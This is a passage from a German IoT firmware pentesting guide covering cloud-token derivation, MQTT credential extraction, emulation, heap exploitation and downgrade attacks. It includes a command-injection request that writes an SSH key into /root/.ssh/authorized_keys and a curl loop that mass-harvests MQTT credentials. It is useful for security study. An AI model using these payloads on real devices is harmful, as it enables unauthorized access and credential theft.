Viele IoT-Hubs rufen die gerätespezifische Konfiguration von einem Cloud-Endpunkt ab, der etwa so aussieht:<sup>[[5]](#references)</sup>

- `https://<api-host>/pf/<deviceId>/<token>`

Bei der Firmware-Analyse stellen Sie möglicherweise fest, dass `<token>` lokal anhand der Geräte-ID und eines hartcodierten geheimen Schlüssels abgeleitet wird, zum Beispiel:

- token = MD5( deviceId || STATIC_KEY ) und als Hexadezimalzahl in Großbuchstaben dargestellt

Bei diesem Design kann jeder, der eine Geräte-ID und den STATIC_KEY kennt, die URL rekonstruieren und die Cloud-Konfiguration abrufen. Dabei werden häufig MQTT-Zugangsdaten im Klartext und Topic-Präfixe offengelegt.

Praktischer Workflow:

1) Geräte-ID aus UART-Bootprotokollen auslesen

- Schließen Sie einen 3,3-V-UART-Adapter (TX/RX/GND) an und zeichnen Sie die Protokolle auf:

```bash
picocom -b 115200 /dev/ttyUSB0
```

- Suchen Sie nach Zeilen, in denen das Muster der Cloud-Konfigurations-URL und die Broker-Adresse ausgegeben werden, zum Beispiel:

```
Online Config URL https://api.vendor.tld/pf/<deviceId>/<token>
MQTT: mqtt://mq-gw.vendor.tld:8001
```

2) STATIC_KEY und Token-Algorithmus aus der Firmware ermitteln

- Laden Sie Binärdateien in Ghidra/radare2 und suchen Sie nach dem Konfigurationspfad ("/pf/") oder der Verwendung von MD5.
- Bestätigen Sie den Algorithmus (z. B. MD5(deviceId||STATIC_KEY)).
- Leiten Sie das Token in Bash ab und wandeln Sie den Digest in Großbuchstaben um:

```bash
DEVICE_ID="d88b00112233"
STATIC_KEY="cf50deadbeefcafebabe"
printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}'
```

3) Cloud-Konfiguration und MQTT-Zugangsdaten auslesen

- Setzen Sie die URL zusammen und rufen Sie mit curl das JSON ab; extrahieren Sie die Geheimnisse mit jq:

```bash
API_HOST="https://api.vendor.tld"
TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
curl -sS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq .
# Fields often include: mqtt host/port, clientId, username, password, topic prefix (tpkfix)
```

4) Klartext-MQTT und schwache Topic-ACLs ausnutzen (falls vorhanden)

- Mit wiederhergestellten Zugangsdaten Wartungsthemen abonnieren und nach sensiblen Ereignissen suchen:

```bash
mosquitto_sub -h <broker> -p <port> -V mqttv311 \
  -i <client_id> -u <username> -P <password> \
  -t "<topic_prefix>/<deviceId>/admin" -v
```

5) Vorhersehbare Geräte-IDs aufzählen (autorisiert und in großem Umfang)

- Viele Ökosysteme verwenden Anbieter-OUI-, Produkt- und Typbytes, gefolgt von einem fortlaufenden Suffix.
- Sie können mögliche IDs iterieren, Token ableiten und Konfigurationen programmgesteuert abrufen:

```bash
API_HOST="https://api.vendor.tld"; STATIC_KEY="cf50deadbeef"; PREFIX="d88b1603" # OUI+type
for SUF in $(seq -w 000000 0000FF); do
  DEVICE_ID="${PREFIX}${SUF}"
  TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
  curl -fsS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq -r '.mqtt.username,.mqtt.password' | sed "/null/d" && echo "$DEVICE_ID"
done
```

Hinweise
- Holen Sie immer eine ausdrückliche Genehmigung ein, bevor Sie versuchen, IDs in großem Umfang aufzuzählen.
- Bevorzugen Sie nach Möglichkeit Emulation oder statische Analyse, um Geheimnisse wiederherzustellen, ohne die Zielhardware zu verändern.


Die Firmware-Emulation ermöglicht eine **dynamische Analyse** des Betriebs eines Geräts oder eines einzelnen Programms. Dieser Ansatz kann aufgrund von Hardware- oder Architekturabhängigkeiten auf Herausforderungen stoßen. Das Übertragen des Root-Dateisystems oder bestimmter Binärdateien auf ein Gerät mit passender Architektur und Endianness, etwa einen Raspberry Pi, oder auf eine vorkonfigurierte virtuelle Maschine kann weitere Tests erleichtern.

### <span class="translation-source-anchor" id="emulating-individual-binaries"></span>Einzelne Binärdateien emulieren

Bei der Untersuchung einzelner Programme ist es entscheidend, die Endianness und die CPU-Architektur des Programms zu bestimmen.

#### <span class="translation-source-anchor" id="example-with-mips-architecture"></span>Beispiel für die MIPS-Architektur

Um eine Binärdatei für die MIPS-Architektur zu emulieren, kann folgender Befehl verwendet werden:

```bash
file ./squashfs-root/bin/busybox
```

Und so installieren Sie die erforderlichen Emulationswerkzeuge:

```bash
sudo apt-get install qemu qemu-user qemu-user-static qemu-system-arm qemu-system-mips qemu-system-x86 qemu-utils
```

Für MIPS (Big-Endian) wird `qemu-mips` verwendet; für Little-Endian-Binärdateien ist `qemu-mipsel` die richtige Wahl.

#### <span class="translation-source-anchor" id="arm-architecture-emulation"></span>Emulation der ARM-Architektur

Bei ARM-Binärdateien läuft der Vorgang ähnlich ab; zur Emulation wird der Emulator `qemu-arm` verwendet.

### <span class="translation-source-anchor" id="full-system-emulation"></span>Emulation des vollständigen Systems

Tools wie [Firmadyne](https://github.com/firmadyne/firmadyne), das [Firmware Analysis Toolkit](https://github.com/attify/firmware-analysis-toolkit) und andere ermöglichen die Emulation der gesamten Firmware, automatisieren den Prozess und unterstützen die dynamische Analyse.

### <span class="translation-source-anchor" id="reconstructing-split-and-verified-root-filesystems-for-emulation"></span>Geteilte und verifizierte Root-Dateisysteme für die Emulation rekonstruieren

Wenn ein SquashFS-Superblock lesbar ist, aber die Offsets der Inode-, Verzeichnis- oder Fragmenttabelle unmöglich erscheinen, sollten Sie `unsquashfs` nicht sofort patchen. Kehren Sie das frühe Boot-Binary zurück und bilden Sie den Blockgerätegraphen nach, den es erstellt: Eingebettete Systeme können zwar eine Root-Partition ausweisen, das eigentliche Dateisystem jedoch mit einer `dm-linear`-Zuordnung erstellen, die um Sektoren aus einer anderen Partition ergänzt wird. Prüfungen, die nur den Superblock betreffen, können erfolgreich sein, obwohl jeder nachfolgende Metadatenblock verschoben ist.<sup>[[11]](#references)</sup>

Reproduzieren Sie die Arithmetik der Firmware exakt. Stellen Sie insbesondere fest, ob Längen in Bytes, 512-Byte-Sektoren oder 4-KiB-Seiten angegeben sind; reproduzieren Sie Verschiebungen und Abschneidungen in der ursprünglichen Reihenfolge und berücksichtigen Sie bei A/B-Layouts die bankabhängigen Endbereiche. Zum Beispiel wird `(partition_bytes >> 12) << 3` zunächst auf eine 4-KiB-Grenze abgerundet und das Ergebnis erst danach in 512-Byte-Sektoren ausgedrückt; wenn man dies durch `partition_bytes // 512` ersetzt, kann sich der angehängte Bereich um einige Kilobyte verschieben und alle nachfolgenden SquashFS-Tabellen beschädigen.<sup>[[11]](#references)</sup>

Ein nützlicher Validierungsablauf ist:<sup>[[11]](#references)</sup>

1. Ermitteln Sie für jedes `dm-linear`-Segment das Quelldatenträgergerät, den Startsektor und die Länge aus der Verifier-/Init-Binärdatei.
2. Verketten oder mappen Sie die Bereiche, ohne ihre Ausrichtungssemantik zu verändern.
3. Falls die Extraktion weiterhin fehlschlägt, durchsuchen Sie nur einen kleinen Bereich um die vorhergesagte Grenze und verlangen Sie mehrere aufeinanderfolgende gültige Metadatenstrukturen, statt sich mit einem plausibel wirkenden Superblock zufriedenzugeben.
4. Führen Sie ein unverändertes `unsquashfs` für das rekonstruierte Image aus; die erfolgreiche Durchquerung aller Verzeichnisse und Fragmente ist ein stärkerer Nachweis als `unsquashfs -stat`.

#### <span class="translation-source-anchor" id="analyst-controlled-dm-verity-replacement"></span>Vom Analysten kontrollierter Austausch von dm-verity

Wenn der Analyst den QEMU-Kernel, das Initramfs und die virtuellen Datenträger kontrolliert, lässt sich ein modifiziertes Root-System starten, indem die Verifizierungs-PID 1 des Herstellers durch ein kleines, statisch gelinktes Init ersetzt wird. Dies ist ein **Austausch der Boot-Kette im Labor**, keine Umgehung von dm-verity, dessen RSA-Signatur, Secure Boot oder eines durch ein TPM versiegelten Schlüssels.<sup>[[11]](#references)</sup>

Das Ersatz-Init sollte die betrieblichen Schritte des ursprünglichen Bootpfads nachbilden: `devtmpfs` einhängen, `setsid()` aufrufen, `/dev/console` mit den Dateideskriptoren 0–2 verbinden, `/proc` und `/sys` einhängen und auf das bereitgestellte Blockgerät warten, das bearbeitete Root-Dateisystem schreibgeschützt einhängen, die Pseudo-Dateisysteme des alten Roots aushängen, den neuen Mount auf `/` verschieben, `chroot` ausführen und mit `execve()` das ursprüngliche `/sbin/init` der Firmware starten. Das Aushängen von `/dev`, `/proc` und `/sys` **vor** `MS_MOVE` verhindert, dass versehentlich Mount-Punkte des neuen Root-Dateisystems ausgehängt werden.<sup>[[11]](#references)</sup>

Halten Sie veränderliche Gerätezustände getrennt vom modifizierten, unveränderlichen Root-Dateisystem. Ein qcow2-Overlay kann den LVM-Zustand des ursprünglichen Datenträgers erhalten, während ein zweiter schreibgeschützter Virtio-Datenträger das bearbeitete SquashFS bereitstellt:<sup>[[11]](#references)</sup>

```bash
qemu-img create -f qcow2 -F raw -b emmc.raw overlay.qcow2
qemu-system-x86_64 ... -kernel bzImage -initrd custom-initramfs.cpio.gz \
  -drive if=none,id=emmc,format=qcow2,file=overlay.qcow2 \
  -device sdhci-pci -device sd-card,drive=emmc \
  -drive if=virtio,format=raw,readonly=on,file=rootfs-edited.squashfs
```

#### <span class="translation-source-anchor" id="offline-image-state-debugging"></span>Offline-Debugging des Image-Zustands

Untersuchen Sie den persistenten Zustand außerhalb des Gasts, wenn langsame Starts, destruktive Startskripte oder unzuverlässige Konsolenprotokollierung die Fehlerursache verschleiern. Binden Sie niemals ein Overlay ein, das gerade von einer laufenden VM verwendet wird; stellen Sie es mit `qemu-nbd` bereit, beschränken Sie die LVM-Erkennung auf die vorgesehene NBD-Partition und deaktivieren Sie die Volume-Gruppe, bevor Sie die Verbindung trennen.<sup>[[11]](#references)</sup>

```bash
sudo modprobe nbd max_part=16
sudo qemu-nbd --connect=/dev/nbd0 overlay.qcow2
sudo vgscan --config 'devices { filter = ["a|/dev/nbd0p4|", "r|.*|"] }'
# inspect/fsck/mount the discovered logical volumes
sudo vgchange -an VG_NAME
sudo qemu-nbd --disconnect /dev/nbd0
```

Schreiben Sie zur wiederholbaren Fehlerisolierung Zeitstempel-Markierungsdateien auf ein stabiles, beschreibbares Volume und überprüfen Sie sie offline; `/dev/kmsg`, FIFOs und flüchtige Konsolen können durch Ratenbegrenzung oder vorzeitiges Beenden eines Prozesses zu falsch-negativen Ergebnissen führen. Vergleichen Sie außerdem exakte Schnittstellen über die verschiedenen Ebenen hinweg, bevor Sie nicht zusammenhängenden Code ändern: `uname -r` mit `/lib/modules/`, die ext4-Funktionen auf dem Datenträger mit der Kernel-Konfiguration und die Mesa-`libGL`-Generation mit der DRI-Treiberschnittstelle und den aus PCI abgeleiteten Treibernamen. Eine Komponente kann vorhanden sein und sogar erfolgreich per `dlopen()` geladen werden, aber dennoch unbrauchbar bleiben, weil ihr Nutzer eine andere ABI erwartet.<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="dynamic-analysis-in-practice"></span>Dynamische Analyse in der Praxis

In dieser Phase wird eine reale oder emulierte Geräteumgebung für die Analyse verwendet. Es ist entscheidend, den Shell-Zugriff auf das Betriebssystem und das Dateisystem aufrechtzuerhalten. Die Emulation bildet Hardwareinteraktionen möglicherweise nicht perfekt nach, sodass gelegentlich ein Neustart der Emulation erforderlich ist. Bei der Analyse sollten das Dateisystem erneut untersucht, offengelegte Webseiten und Netzwerkdienste ausgenutzt und Schwachstellen im Bootloader erforscht werden. Tests der Firmware-Integrität sind entscheidend, um potenzielle Backdoor-Schwachstellen zu erkennen.

## <span class="translation-source-anchor" id="runtime-analysis-techniques"></span>Techniken zur Laufzeitanalyse

Bei der Laufzeitanalyse wird mit einem Prozess oder einer Binärdatei in ihrer Betriebsumgebung interagiert. Dabei kommen Tools wie gdb-multiarch, Frida und Ghidra zum Setzen von Haltepunkten sowie zum Erkennen von Schwachstellen durch Fuzzing und andere Techniken zum Einsatz.

Für eingebettete Ziele ohne vollständigen Debugger **kopieren Sie ein statisch gelinktes `gdbserver`** auf das Gerät und verbinden Sie sich remote damit:<sup>[[6]](#references)</sup>

```bash
# On device
gdbserver :1234 /usr/bin/targetd
```

```bash
# On host
gdb-multiarch /path/to/targetd
target remote <device-ip>:1234
```

### <span class="translation-source-anchor" id="zigbee--radio-co-processor-message-mapping"></span>Zuordnung von Zigbee-/Funk-Coprozessor-Nachrichten

Bei IoT-Hubs ist der RF-Stack oft zwischen einem **Funk-MCU** und einem Linux-Prozess im Userland aufgeteilt. Ein nützlicher Arbeitsablauf besteht darin, den Pfad nachzuverfolgen:<sup>[[8]](#references)</sup>

1. **RF-Frame** über Funk
2. **Parser auf der Controllerseite** im Funk-MCU
3. **Serielles/UART-Text- oder TLV-Protokoll** , das an Linux weitergeleitet wird (zum Beispiel `/dev/tty*`)
4. **Anwendungsdispatcher** im Haupt-Daemon
5. **Protokollspezifischer Handler / Zustandsautomat**

Diese Architektur schafft zwei Ziele für das Reverse Engineering statt eines. Wenn der Controller binäre Funk-Frames in ein Textprotokoll wie `Group,Command,arg1,arg2,...` umwandelt, sollten Sie Folgendes ermitteln:

- Die **Nachrichtengruppen** und Dispatch-Tabellen
- Welche Nachrichten aus dem **Netzwerk** stammen können und welche vom Controller selbst
- Die genauen **herstellerspezifischen Unterscheidungsfelder** (zum Beispiel Zigbee-`manufacturer_code` und benutzerdefiniertes `cluster_command`)
- Welche Handler nur während der Phasen **Inbetriebnahme**, Erkennung oder Firmware-/Modell-Download erreichbar sind

Erfassen Sie bei Zigbee speziell den Pairing-Verkehr und prüfen Sie, ob das Ziel noch den standardmäßigen **Link Key** `ZigBeeAlliance09` verwendet. Ist dies der Fall, kann das Mitschneiden des Inbetriebnahmeverkehrs den **Network Key** offenlegen. Installationscodes in Zigbee 3.0 verringern dieses Risiko; halten Sie daher fest, ob das getestete Gerät sie tatsächlich erzwingt.

### <span class="translation-source-anchor" id="manufacturer-specific-protocol-handlers-and-fsm-gated-reachability"></span>Herstellerspezifische Protokoll-Handler und durch FSMs eingeschränkte Erreichbarkeit

Herstellerspezifische Zigbee-/ZCL-Befehle sind oft ein besseres Ziel als standardisierte Cluster, da sie **benutzerdefinierten Parsing-Code** und interne **FSMs** ansteuern, deren Validierung weniger erprobt ist.<sup>[[8]](#references)</sup>

Praktischer Workflow:

- Analysieren Sie den Befehlsdispatcher rückwärts, bis Sie den **nur für Herstellerbefehle zuständigen Handler** finden.
- Ermitteln Sie die Tabellen für **FSM-Zustand**, **Ereignis**, **Prüfung**, **Aktion** und **Folgezustand** .
- Identifizieren Sie **Übergangszustände** , die automatisch fortschreiten, sowie Wiederholungs-/Fehlerzweige, die angreiferkontrollierten Zustand schließlich zurücksetzen oder freigeben.
- Stellen Sie fest, welche legitimen Protokollaustausche erforderlich sind, um den Daemon in den verwundbaren Zustand zu versetzen, statt davon auszugehen, dass der fehlerhafte Handler immer erreichbar ist.

Bei zeitkritischen Protokollen kann die Paketwiedergabe über ein Python-Framework zu langsam sein. Zuverlässiger ist es, ein legitimes Gerät auf echter Hardware (zum Beispiel einem **nRF52840**) mit einem Stack in Herstellerqualität zu emulieren, damit sich die korrekten **Endpunkte**, **Attribute** und das richtige Commissioning-Timing verwenden lassen.

### <span class="translation-source-anchor" id="fragmented-download-bug-class-in-embedded-daemons"></span>Fehlerklasse bei fragmentierten Downloads in eingebetteten Daemons

Eine wiederkehrende Firmware-Fehlerklasse tritt bei **fragmentierten Blob-/Modell-/Konfigurationsdownloads** auf:<sup>[[8]](#references)</sup>

1. Das **erste Fragment** (`offset == 0`) speichert `ctx->total_size` und weist `malloc(total_size)` zu.
2. Spätere Fragmente validieren nur die angreiferkontrollierten **paketlokalen** Felder wie `packet_total_size >= offset + chunk_len`.
3. Beim Kopieren wird `memcpy(&ctx->buffer[offset], chunk, chunk_len)` verwendet, ohne die **ursprünglich zugewiesene Größe** zu prüfen.

Dadurch kann ein Angreifer Folgendes senden:

- Ein erstes gültiges Fragment mit einer **kleinen** angegebenen Gesamtgröße, um eine kleine Heap-Zuweisung zu erzwingen.
- Ein späteres Fragment mit dem **erwarteten Offset** , aber einem größeren `chunk_len`.
- Eine gefälschte paketlokale Größenangabe, die die erneuten Prüfungen besteht und dennoch den ursprünglich zugewiesenen Puffer überlaufen lässt.

Liegt der verwundbare Pfad hinter einer Commissioning-Logik, muss der Exploit genug **Geräteemulation** umfassen, um das Ziel vor dem Senden der fehlerhaften Fragmente in den erwarteten Modell- oder Blob-Downloadzustand zu versetzen.

### <span class="translation-source-anchor" id="protocol-driven-free-triggers"></span>Protokollgesteuerte `free()`-Auslöser

Bei eingebetteten Daemons besteht der einfachste Weg, Heap-Metadaten auszunutzen, häufig nicht darin, „auf die Bereinigung zu warten“, sondern darin, **die protokolleigene Fehlerbehandlung zu erzwingen**:<sup>[[8]](#references)</sup>

- Senden Sie fehlerhafte Folgefragmente, um die FSM in **Wiederholungs-** oder **Fehlerzustände** zu versetzen.
- Überschreiten Sie den Wiederholungsgrenzwert, damit der Daemon den **Kontext zurücksetzt** und den beschädigten Puffer freigibt.
- Nutzen Sie dieses vorhersagbare `free()`, um allocatorseitige Primitiven auszulösen, bevor der Prozess aus anderen Gründen abstürzt.

Dies ist besonders nützlich bei **musl-/uClibc-/dlmalloc-ähnlichen** Allokatoren unter Embedded Linux, wo sich Chunk-Metadaten so beschädigen lassen, dass die Unlink-/Unbin-Logik zu einem Schreibprimitiv wird. Ein stabiles Muster besteht darin, ein **Größenfeld** zu beschädigen, um die Traversierung des Allokators zu **Fake-Chunks umzulenken, die im übergelaufenen Puffer vorbereitet wurden**, statt sofort echte Bin-Zeiger zu überschreiben und den Prozess zum Absturz zu bringen.

## <span class="translation-source-anchor" id="binary-exploitation-and-proof-of-concept"></span>Binäre Exploitation und Proof of Concept

Die Entwicklung eines PoC für erkannte Schwachstellen erfordert ein tiefes Verständnis der Zielarchitektur und Programmierkenntnisse in hardwarenahen Sprachen. Binäre Laufzeitschutzmechanismen sind in eingebetteten Systemen selten, doch wenn sie vorhanden sind, können Techniken wie Return-Oriented Programming (ROP) erforderlich sein.

### <span class="translation-source-anchor" id="uclibc-fastbin-exploitation-notes-embedded-linux"></span>Hinweise zur uClibc-Fastbin-Exploitation (Embedded Linux)

- **Fastbins + Konsolidierung:** uClibc verwendet Fastbins, ähnlich wie glibc. Eine spätere große Speicherzuweisung kann `__malloc_consolidate()` auslösen; daher muss ein Fake-Chunk die Prüfungen bestehen (plausible Größe, `fd = 0` und benachbarte Chunks, die als „belegt“ gelten).<sup>[[6]](#references)</sup>
- **Nicht-PIE-Binärdateien unter ASLR:** Wenn ASLR aktiviert ist, die Hauptbinärdatei aber **kein PIE** verwendet, sind die Adressen in `.data/.bss` innerhalb der Binärdatei stabil. Sie können einen Bereich anvisieren, der bereits einem gültigen Heap-Chunk-Header ähnelt, damit eine Fastbin-Allokation auf einer **Funktionszeigertabelle** landet.
- **Parser-stoppendes NUL:** Beim Parsen von JSON kann ein `\x00` in der Payload das Parsen beenden, während nachfolgende, vom Angreifer kontrollierte Bytes für einen Stack-Pivot bzw. eine ROP-Kette erhalten bleiben.
- **Shellcode über `/proc/self/mem`:** Eine ROP-Kette, die `open("/proc/self/mem")`, `lseek()` und `write()` aufruft, kann ausführbaren Shellcode in einem bekannten Mapping platzieren und zu ihm springen.

## <span class="translation-source-anchor" id="prepared-operating-systems-for-firmware-analysis"></span>Vorbereitete Betriebssysteme für die Firmwareanalyse

Betriebssysteme wie [AttifyOS](https://github.com/adi0x90/attifyos) und [EmbedOS](https://github.com/scriptingxss/EmbedOS) stellen vorkonfigurierte Umgebungen für Sicherheitstests von Firmware bereit, die mit den erforderlichen Tools ausgestattet sind.

## <span class="translation-source-anchor" id="prepared-oss-to-analyze-firmware"></span>Vorbereitete Betriebssysteme zur Analyse von Firmware

- [**AttifyOS**](https://github.com/adi0x90/attifyos): AttifyOS ist eine Distribution, die Sie bei der Sicherheitsbewertung und bei Penetrationstests von Geräten des Internets der Dinge (IoT) unterstützen soll. Sie spart viel Zeit, indem sie eine vorkonfigurierte Umgebung mit allen erforderlichen installierten Tools bereitstellt.
- [**EmbedOS**](https://github.com/scriptingxss/EmbedOS): Ein auf Ubuntu 18.04 basierendes Betriebssystem für eingebettete Sicherheitstests, das bereits mit Tools für Firmware-Sicherheitstests ausgestattet ist.

## <span class="translation-source-anchor" id="firmware-downgrade-attacks--insecure-update-mechanisms"></span>Firmware-Downgrade-Angriffe und unsichere Aktualisierungsmechanismen

Selbst wenn ein Hersteller kryptografische Signaturprüfungen für Firmware-Images implementiert, **wird der Schutz vor Versions-Rollbacks (Downgrades) häufig ausgelassen**. Wenn der Boot- oder Recovery-Loader die Signatur nur mit einem eingebetteten öffentlichen Schlüssel überprüft, aber die *Version* (oder einen monoton steigenden Zähler) des zu flashenden Images nicht vergleicht, kann ein Angreifer legitim eine **ältere, verwundbare Firmware installieren, die weiterhin eine gültige Signatur trägt** und dadurch bereits behobene Schwachstellen erneut einführen.<sup>[[4]](#references)</sup>

Typischer Angriffsablauf:

1. **Ein älteres signiertes Image beschaffen**
   * Laden Sie es vom öffentlichen Download-Portal, CDN oder der Support-Website des Herstellers herunter.
   * Extrahieren Sie es aus zugehörigen Mobil- oder Desktop-Anwendungen (z. B. aus `assets/firmware/` in einer Android-APK).
   * Rufen Sie es aus Drittanbieterarchiven wie VirusTotal, Internetarchiven, Foren usw. ab.
2. **Das Image auf das Gerät hochladen oder dort bereitstellen** , und zwar über einen beliebigen verfügbaren Aktualisierungskanal:
   * Web-UI, API der Mobil-App, USB, TFTP, MQTT usw.
   * Viele IoT-Geräte für Verbraucher bieten *nicht authentifizierte* HTTP(S)-Endpunkte, die Base64-kodierte Firmware-Blobs akzeptieren, serverseitig dekodieren und eine Wiederherstellung oder Aktualisierung auslösen.
3. Nutzen Sie nach dem Downgrade eine Schwachstelle aus, die in einer neueren Version behoben wurde (zum Beispiel einen später hinzugefügten Filter gegen Command Injection).
4. Optional können Sie nach erfolgreicher Persistenz wieder das neueste Image flashen oder Aktualisierungen deaktivieren, um eine Entdeckung zu vermeiden.

### <span class="translation-source-anchor" id="example-command-injection-after-downgrade"></span>Beispiel: Command Injection nach einem Downgrade

```http
POST /check_image_and_trigger_recovery?md5=1; echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC...' >> /root/.ssh/authorized_keys HTTP/1.1
Host: 192.168.0.1
Content-Type: application/octet-stream
Content-Length: 0
```

In der verwundbaren (heruntergestuften) Firmware wird der Parameter `md5` ohne Bereinigung direkt an einen Shell-Befehl angehängt. Dadurch können beliebige Befehle eingeschleust werden (hier: SSH-Schlüsselzugriff mit Root-Rechten aktivieren). Spätere Firmware-Versionen führten einen einfachen Zeichenfilter ein, doch mangels Downgrade-Schutz ist die Korrektur wirkungslos.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="extracting-firmware-from-mobile-apps"></span>Firmware aus mobilen Apps extrahieren

Viele Hersteller bündeln vollständige Firmware-Images in ihren zugehörigen mobilen Apps, damit die App das Gerät über Bluetooth/WLAN aktualisieren kann. Diese Pakete sind in der APK/APEX häufig unverschlüsselt unter Pfaden wie `assets/fw/` oder `res/raw/` gespeichert. Mit Tools wie `apktool`, `ghidra` oder sogar einfachem `unzip` lassen sich signierte Images extrahieren, ohne die physische Hardware anzufassen.<sup>[[4]](#references)</sup>

```
$ apktool d vendor-app.apk -o vendor-app
$ ls vendor-app/assets/firmware
firmware_v1.3.11.490_signed.bin
```

### <span class="translation-source-anchor" id="updater-only-anti-rollback-bypass-in-ab-slot-designs"></span>Umgehung des Anti-Rollback-Schutzes, der nur im Updater bei A/B-Slot-Designs greift

Einige Hersteller implementieren zwar eine Anti-Downgrade-**Ratsche**, aber nur in der Logik des *Updaters* (etwa in einer UDS-Routine über CAN, einem Recovery-Befehl oder einem OTA-Agenten im Userspace). Wenn der **Bootloader** später nur die Image-Signatur/CRC prüft und der Partitionstabelle oder den Slot-Metadaten vertraut, lässt sich der Rollback-Schutz weiterhin umgehen.<sup>[[7]](#references)</sup>

Typisches schwaches Design:

- Die Firmware-Metadaten enthalten sowohl einen Versionsdeskriptor als auch eine **Sicherheitsratsche** / einen monotonen Zähler.
- Der Updater vergleicht den Ratschenwert des Images mit einem im persistenten Speicher abgelegten Wert und weist ältere signierte Images zurück.
- Der Bootloader parst diese Ratchet-Struktur **nicht** und überprüft vor dem Starten des ausgewählten Slots nur Header, CRC und Signatur.
- Die Slot-Aktivierung wird separat in einer Partitionstabelle oder einem generationsbezogenen Zähler pro Slot gespeichert und ist **nicht kryptografisch** an den exakten Firmware-Hash gebunden, der validiert wurde.

Dadurch entsteht in Dual-Slot-Systemen eine Primitive nach dem Muster **ein Image validieren / ein anderes Image booten** . Wenn der Angreifer den Updater dazu bringen kann, Slot B mithilfe eines aktuellen signierten Images als nächstes Bootziel zu markieren, und Slot B anschließend vor dem Neustart überschreiben kann, bootet der Bootloader möglicherweise dennoch das Downgrade-Image, da er nur den bereits übernommenen Slot-Metadaten vertraut.

Häufiges Angriffsmuster:

1. Eine **aktuelle signierte** Firmware in den passiven Slot laden und die normale Validierungs-/Umschaltroutine ausführen, sodass das Layout diesen Slot als nächstes aktives Ziel markiert.
2. **Noch nicht neu starten**. In derselben Sitzung die Routine zur Slot-Vorbereitung bzw. zum Löschen erneut aufrufen.
3. Veraltete Boot-Status- oder Slot-Auswahl-Logik ausnutzen, damit der Updater **denselben physischen Slot** löscht, der gerade zum aktiven Slot gemacht wurde.
4. Eine **ältere, aber weiterhin signierte** Firmware in diesen Slot schreiben.
5. Die Validierungsroutine, die die Ratsche durchsetzt, überspringen und direkt neu starten.
6. Der Bootloader wählt den aktivierten Slot aus, prüft nur Signatur/Integrität und bootet das alte Image.

Worauf beim Reverse Engineering von A/B-Update-Implementierungen zu achten ist:

- Die Slot-Auswahl wird aus **Boot-Flags** abgeleitet, die nach einem erfolgreichen Wechsel nicht aktualisiert werden.
- Eine Routine im Stil von `prepare_passive_slot()`, die einen Slot anhand eines veralteten Zustands statt anhand des **aktuellen festgeschriebenen Layouts** löscht.
- Eine Funktion im Stil von `part_write_layout()`, die lediglich einen **Generationszähler** bzw. ein Aktiv-Flag erhöht und den Hash des validierten Images nicht speichert.
- Ratchet-Prüfungen, die im Userspace oder im Updater-Code implementiert sind, aber **nicht** in den ROM-, Bootloader- oder Secure-Boot-Stufen.
- Lösch- oder Wiederherstellungsroutinen, die den Slot weiterhin als bootfähig markieren, obwohl sein Inhalt entfernt und neu geschrieben wurde.

### <span class="translation-source-anchor" id="checklist-for-assessing-update-logic"></span>Checkliste zur Bewertung der Update-Logik

* Ist der Transport zum *Update-Endpunkt* und dessen Authentifizierung ausreichend geschützt (TLS + Authentifizierung)?
* Vergleicht das Gerät vor dem Flashen **Versionsnummern** oder einen **monotonen Anti-Rollback-Zähler** ?
* Wird das Image innerhalb einer Secure-Boot-Kette überprüft (z. B. durch Signaturprüfungen im ROM-Code)?
* Setzt der **Bootloader denselben Ratchet wie der Updater durch** , statt nur die Signatur/CRC zu prüfen?
* Sind die Metadaten zur Slot-Aktivierung **an den validierten Firmware-Digest bzw. die Version gebunden**, oder kann ein Slot nach seiner Aktivierung geändert werden?
* Wird das Gerät nach einem erfolgreichen Slot-Wechsel zu einem Neustart gezwungen, oder sind nachfolgende Update-/Löschroutinen weiterhin in derselben Sitzung erreichbar?
* Führt der Userland-Code zusätzliche Plausibilitätsprüfungen durch (z. B. zulässige Partitionszuordnung, Modellnummer)?
* Verwenden *partielle* oder *Backup* -Update-Abläufe dieselbe Validierungslogik?

> 💡  Fehlt etwas davon, ist die Plattform wahrscheinlich anfällig für Rollback-Angriffe.

## <span class="translation-source-anchor" id="vulnerable-firmware-to-practice"></span>Verwundbare Firmware zum Üben

Um das Aufspüren von Firmware-Schwachstellen zu üben, kannst du mit den folgenden verwundbaren Firmware-Projekten beginnen.

- OWASP IoTGoat
  - [https://github.com/OWASP/IoTGoat](https://github.com/OWASP/IoTGoat)
- Das verdammt verwundbare Router-Firmware-Projekt
  - [https://github.com/praetorian-code/DVRF](https://github.com/praetorian-code/DVRF)
- Verdammt verwundbarer ARM-Router (DVAR)
  - [https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html](https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html)
- ARM-X
  - [https://github.com/therealsaumil/armx#downloads](https://github.com/therealsaumil/armx#downloads)
- Azeria-Labor-VM 2.0
  - [https://azeria-labs.com/lab-vm-2-0/](https://azeria-labs.com/lab-vm-2-0/)
- Verdammt verwundbares IoT-Gerät (DVID)
  - [https://github.com/Vulcainreo/DVID](https://github.com/Vulcainreo/DVID)

### <span class="translation-source-anchor" id="compare-a-vulnerable-iot-image-with-its-corrected-twin"></span>Vergleichen Sie ein anfälliges IoT-Image mit seinem korrigierten Gegenstück

[IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench) stellt synthetische Yocto-`qemuarm64`-Images mit einem Geräteprofil und einer Schwachstelle pro Image sowie korrigierte Gegenstücke zum Vergleich bereit.<sup>[[16]](#references)</sup> Dies sind Labor-Images, **keine Firmware von Herstellern**: Bei einigen funkbasierten Szenarien werden Anwendungsframes über MQTT oder TCP übertragen, statt die Funkverbindung zu emulieren.<sup>[[17]](#references)</sup> Führen Sie sie ausschließlich in einer isolierten, entbehrlichen Umgebung aus; setzen Sie weitergeleitete Ports keinen nicht vertrauenswürdigen Netzwerken aus.<sup>[[16]](#references)</sup>

